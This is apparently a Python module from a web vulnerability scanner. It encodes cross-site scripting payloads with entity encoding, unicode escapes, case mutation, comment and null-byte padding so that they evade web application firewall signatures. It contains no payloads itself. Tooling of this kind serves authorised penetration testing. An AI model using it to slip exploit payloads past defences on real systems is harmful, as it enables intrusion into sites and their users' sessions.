"""
WAF-evasion encoding layer.

Takes a rendered exploit payload and returns an ordered list of encoded
variants. The scanner tries the raw payload first, then walks this list
until one reflects. Each variant is (name, encoded_payload, match_string).

match_string is what the scanner looks for in the response to decide the
variant reflected:
  - for most variants it is the sent string itself;
  - for the html_entity variants it is the DECODED (raw) payload, because
    an entity-encoded payload can only execute if the server decodes the
    entities and reflects raw markup. If the server reflects the entity
    text verbatim it displays as text and must NOT count as a hit.

Techniques:
  - html_entity   : decimal / hex entity-encode dangerous chars
  - unicode_esc   : \\uXXXX escape inside JS contexts (js_string/js_block only)
  - case_mutation : random-case tag/attr names only (JS is case-sensitive)
  - mixed         : entity + case, entity + unicode
  - null_byte     : trailing %00 / comment padding
  - comment_pad   : //- and /**/ padding to break signature regexes
"""
import random, re
from typing import Optional

from payloads import EVASION_ORDER

# Characters that WAF signatures key on -> entity-encode them.
_ENT = {
    "<": "&#60;", ">": "&#62;", '"': "&#34;",
    "'": "&#39;", "(": "&#40;", ")": "&#41;",
    "=": "&#61;", "`": "&#96;",
}

def _hex_ent(s):
    return "".join(f"&#x{ord(c):x};" if c in _ENT else c for c in s)

def _dec_ent(s):
    return "".join(_ENT.get(c, c) for c in s)

def _flip_case(s):
    return "".join(c.upper() if random.random() < 0.5 else c.lower() for c in s)

_TAG_NAME_RE = re.compile(r"(</?)([A-Za-z][A-Za-z0-9]*)")
_ATTR_NAME_RE = re.compile(r"([A-Za-z][A-Za-z0-9_-]*)(?=\s*=)")

def _case_mutate(s):
    """Randomise the case of HTML tag and attribute names only.

    JS code and quoted values are left untouched because JS is
    case-sensitive (mutating `setTimeout` or a base64 blob breaks the
    payload). The exploit JS lives inside quoted attribute values (or
    between <script> tags, which are not inside a tag at all), so only
    the part of each tag before its first quoted value is mutated.
    The tag scan is quote-aware: a `>` inside a quoted value does not
    end the tag.
    """
    out = []
    i, n = 0, len(s)
    while i < n:
        lt = s.find("<", i)
        if lt == -1:
            out.append(s[i:])
            break
        out.append(s[i:lt])
        # scan the tag, respecting quotes, to find its closing '>'
        j = lt + 1
        quote = None
        while j < n:
            c = s[j]
            if quote:
                if c == quote:
                    quote = None
            elif c in ("'", '"'):
                quote = c
            elif c == ">":
                break
            j += 1
        tag = s[lt:j + 1] if j < n else s[lt:]
        # only mutate the prefix before the first quote in the tag
        qpos = len(tag)
        for q in ("'", '"'):
            p = tag.find(q)
            if p != -1:
                qpos = min(qpos, p)
        head, tail = tag[:qpos], tag[qpos:]
        head = _TAG_NAME_RE.sub(
            lambda m: m.group(1) + _flip_case(m.group(2)), head, count=1)
        head = _ATTR_NAME_RE.sub(
            lambda m: _flip_case(m.group(1)), head)
        out.append(head + tail)
        i = lt + len(tag)
    return "".join(out)

def _unicode_esc(s):
    # escape only inside JS-ish chars, leave markup alone
    return "".join(f"\\u{ord(c):04x}" if c in "<>\"'()=" else c for c in s)

def _comment_pad(s):
    # insert /**/ between tokens and pad with // at end
    s = re.sub(r"(onerror|onload|src|href)=", r"\1/**/=", s, flags=re.I)
    return s + "//"

def _null_pad(s):
    return s + "%00"

# Generator functions, keyed by the names in payloads.EVASION_ORDER.
# The scanner walks EVASION_ORDER, so the order lives in one place.
_GENERATORS = {
    "html_entity_dec": _dec_ent,
    "html_entity_hex": _hex_ent,
    "case_mutation":   _case_mutate,
    "unicode_esc":     _unicode_esc,
    "comment_pad":     _comment_pad,
    "mixed_ent_case":  lambda s: _case_mutate(_dec_ent(s)),
    "mixed_ent_uni":   lambda s: _unicode_esc(_dec_ent(s)),
    "null_pad":        _null_pad,
}

# Variants whose match_string is the decoded (raw) payload, not the sent
# string (see module docstring).
_DECODED_MATCH = {"html_entity_dec", "html_entity_hex"}

# Contexts where a \uXXXX escape can still execute.
_UNICODE_CONTEXTS = {"js_string", "js_string_sq", "js_block"}


def variants(payload: str, ctx: Optional[str] = None):
    """
    Return [(name, encoded, match_string)] for every generator in
    EVASION_ORDER. Dedupes identical outputs so we don't retry the same
    string (e.g. the mixed variants collapse onto the plain entity
    variant once case/unicode mutation has nothing left to change).
    The unicode_esc variant is only returned for JS contexts, where a
    \\uXXXX escape can still execute.
    """
    seen, out = {payload}, []
    for name in EVASION_ORDER:
        fn = _GENERATORS.get(name)
        if fn is None:
            continue
        if name == "unicode_esc" and ctx not in _UNICODE_CONTEXTS:
            continue
        try:
            v = fn(payload)
        except Exception:
            continue
        if not v or v in seen:
            continue
        seen.add(v)
        match = payload if name in _DECODED_MATCH else v
        out.append((name, v, match))
    return out
